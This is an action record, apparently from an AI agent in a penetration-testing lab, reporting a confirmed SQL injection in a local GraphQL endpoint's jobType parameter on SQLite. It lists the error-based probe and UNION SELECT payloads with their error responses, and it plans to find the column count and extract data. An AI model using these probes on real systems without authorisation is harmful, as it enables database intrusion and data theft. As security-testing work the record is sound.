# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 注入点已确认，输出证据并收口

## Params

```json
{"@action":"output_evidence","evidence":"## SQL注入点确认 (jobType参数)\n\n- **端点**: http://127.0.0.1:32809/graphql/\n- **注入参数**: jobs(jobType: String!)\n- **数据库类型**: SQLite (错误信息 \"unrecognized token\" 为 SQLite 特征)\n- **报错注入**: 可用 — 单引号闭合触发 SQL 错误回显\n- **UNION注入**: 可用 — 1/2/3列均返回 \"SELECTs to the left and right of UNION do not have the same number of result columns\"，证明 UNION 被解析但列数不匹配，需继续递增\n- **时间盲注**: 未测试（报错注入已可用，无需时间盲注）\n\n### 基线响应\n- `jobs(jobType: \"normal\")` → `{\"data\": {\"jobs\": []}}` (200, 空数组)\n\n### 注入探针响应\n- `normal'` → `\"unrecognized token: \\\"'normal''\\\"\"` (200, error路径=[\"jobs\"])\n- `normal' UNION SELECT 1-- ` → 列数不匹配错误\n- `normal' UNION SELECT 1,2-- ` → 列数不匹配错误  \n- `normal' UNION SELECT 1,2,3-- ` → 列数不匹配错误\n\n### 结论\n注入点确认存在，SQLite数据库，报错回显+UNION均可用。后续需确定列数(尝试4+)并提取数据。","human_readable_thought":"注入点已确认，输出证据并收口","identifier":"sqli_confirmed_sqlite","next_movements":[{"content":"SQLi注入点已确认：jobType参数，SQLite，报错+UNION可用","id":"sqli_point_discovery","op":"done"}]}
```

